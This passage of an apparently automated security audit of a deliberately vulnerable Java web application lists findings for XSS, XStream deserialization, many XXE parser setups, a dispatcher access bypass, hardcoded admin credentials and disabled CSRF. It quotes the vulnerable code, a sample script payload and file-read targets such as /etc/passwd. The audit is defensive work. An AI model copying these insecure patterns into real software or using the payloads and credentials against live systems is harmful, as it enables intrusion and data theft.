RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The attacker controls which internal path the request is dispatched to. Because `RequestDispatcher.forward` re-dispatches within the same application context and the response is streamed back, the endpoint can be abused to reach internal/admin routes that are otherwise not directly addressable or are protected by a different mapping, effectively bypassing intended access controls (and leaking internal error details via the printed stack trace).

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped `/xss/reflect` parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The attacker-controlled `xss` parameter is returned verbatim in the response body. With an `text/html`-style response, a payload such as `<script>alert(1)</script>` can be reflected to a victim and execute in the application origin.

### [HIGH] Stored XSS via raw cookie value and unescaped `/xss/stored/show`
- **File**: `src/main/java/org/joychou/controller/XSS.java:42`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/store")
@ResponseBody
public String store(String xss, HttpServletResponse response) {
    Cookie cookie = new Cookie("xss", xss);
    response.addCookie(cookie);
    return "Set param into cookie";
}

@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: `/stored/store` writes the unescaped user input into the `xss` cookie, and `/stored/show` reads that cookie back and returns it unescaped. A stored script payload can be replayed to anyone viewing the endpoint, executing in the application origin. The cookie is also not marked `HttpOnly`/`Secure`/`SameSite`, removing additional protection.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XML deserialization via XStream with unrestricted type permissions
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads an attacker-controlled request body and deserializes it with XStream while granting permission for any type. An unauthenticated remote attacker can submit a crafted XML payload to `/xstream` that invokes attacker-controlled classes/gadget chains to achieve remote code execution or other severe application compromise. The surrounding `PostMapping` does not add authorization, and `AnyTypePermission.ANY` defeats XStream's type-whitelist protection, so the vulnerable behavior exists regardless of the version comment.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] Unsafe XMLReader parsing without disabling DTDs / external entities (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611 (Improper Restriction of XML External Entity Reference)
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The request body is parsed directly by a default XMLReader that allows external general/parameter entities and doctype declarations. An attacker can POST a payload containing `<!ENTITY>` declarations referencing `file:///` or remote URIs to read local files or trigger SSRF.

### [HIGH] Unsafe jdom2 SAXBuilder parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Default SAXBuilder does not restrict DTD/external entities, so attacker-supplied XML with external entities is processed, enabling local file disclosure/SSRF.

### [HIGH] Unsafe dom4j SAXReader parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's default SAXReader allows external entities; attacker input can read arbitrary files or fetch remote resources.

### [HIGH] Unsafe SAXParser parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: SAXParserFactory is created without setting disallow-doctype-decl or disabling external entities, so external entity expansion is possible.

### [HIGH] Unsafe Digester parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Default Digester does not disable DTDs/external entities; attacker-supplied XML can exploit XXE.

### [HIGH] Unsafe DocumentBuilder parsing with response reflection (XXE / file disclosure)
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The parser is not configured to disallow DTD/external entities, and parsed content (including entity-expanded file contents) is reflected in the returned response string, giving direct file disclosure to the caller.

### [HIGH] Unsafe DocumentBuilder with XInclude enabled (XXE / file disclosure)
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude plus a DocumentBuilderFactory with no DTD/entity restrictions lets attackers include local/remote resources via `<xi:include>`, disclosing files; the code iterates the resulting nodes for inbound testing of the expansion.

### [HIGH] Unsafe SAXParser XMLReader parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: No features are set on the factory/reader; the body is parsed with default entity processing, enabling XXE.

### [HIGH] Unsafe DocumentHelper.parseText parsing (XXE)
- **File**: `src/main/java/org/joychou/controller/XXE.java:391`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: Parses attacker-controlled XML with default entity handling (the comment notes it requires dom4j >= 2.1.1 to disable ENTITY), enabling external entity expansion for file read/SSRF.

### [HIGH] Unsafe XPath/JSON-path payload processing (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
- **Explanation**: The endpoint binds attacker-controlled input via `@XBRead("//userName")` through xmlbeam without restrictions, exploiting the known XMLBean/XPath injection behavior (CVE-2018-1259) to read attacker-influenced nodes.

No other vulnerabilities were found beyond the above; the `/sec` endpoints correctly set the disallow-doctype and external-entity features and were not reported.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] Unsafe parsing of attacker-controlled OOXML files (XXE) via Apache POI

- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The `/ooxml/readxlsx` endpoint accepts an unauthenticated multipart file and feeds its stream directly into `XSSFWorkbook`. With Apache POI versions affected by the XXE/parser vulnerability (the file's own comment notes 3.10 and below are vulnerable, and 3.14 and below have DoS issues), a crafted `.xlsx` containing a malicious XML DTD can trigger external entity expansion. An attacker can read local files (e.g., `/etc/passwd` or application config containing secrets) or trigger resource consumption/DoS against the server. The fix is to upgrade POI to 3.15+, and/or disable external entities and validate/sanitize uploads.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) vulnerability via xlsx-streamer StreamingReader
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: `StreamingReader.builder().open(...)` parses an attacker-supplied XLSX (ZIP/XML) without disabling external entity processing/DTD loading. An unauthenticated user can POST a crafted `.xlsx` file to `/xlsx-streamer/readxlsx` containing a malicious external entity in `xl/workbook.xml`, causing the parser to resolve external entities. Depending on parser configuration this can leak local files (e.g., `/etc/passwd`), internal resources, or trigger out-of-band requests, and potentially lead to denial of service via entity expansion. The file itself notes the fix is updating `xlsx-streamer` to 2.1.0 or above.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded credentials in source code
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Two accounts (including an ADMIN account) with statically known, weak passwords (`joychou123`, `admin123`) are embedded in the source tree. Anyone with read access to the repository — or who can obtain the compiled artifact or source from any distribution channel — can log in directly as admin and bypass authentication entirely.

### [HIGH] Plaintext password comparison (no password encoder)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:111`
- **CWE**: CWE-256
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: No `.passwordEncoder(...)` is configured on the `AuthenticationManagerBuilder`, so Spring Security falls back to a plaintext (null-encoder) password comparison for the in-memory `UserDetails`. Passwords are stored and checked in cleartext; any exposure of the repository or of the application state yields directly reusable credentials, and the authentication scheme cannot withstand any encoding-strength regression.

### [MEDIUM] CSRF protection disabled by default (property-gated matcher)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:53`
- **CWE**: CWE-352
- **Evidence**:
```java
// return false表示不校验csrf
if (!csrfEnabled) {
    return false;
}
return allowedMethods.contains(request.getMethod());
```
- **Explanation**: The `csrfRequestMatcher` explicitly returns `false` (skip CSRF validation) whenever the `joychou.security.csrf.enabled` property is not truthy — the field is even initialized to `false`. CSRF validation is therefore OFF unless explicitly enabled via configuration, and an operator who leaves the default setting exposes all state-changing requests (form posts, etc.) to cross-site request forgery. Combined with `ignoringAntMatchers(csrfExcludeUrl)` and client-side-trusted token handling, a misconfigured deployment silently runs without CSRF protection.

_No vulnerabilities found._

## src/main/resources/logback-online.xml

### [LOW] JMX management interface exposed by logback
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` registers logback JMX MBeans at runtime, exposing runtime log configuration/control to anything that can connect to the JMX environment. If JMX is reachable or the process has a local/remote JMX agent/console available, an attacker can inspect or change logging state and potentially disrupt log handling or reveal internal log/configuration details. It should be disabled or tightly protected in production.
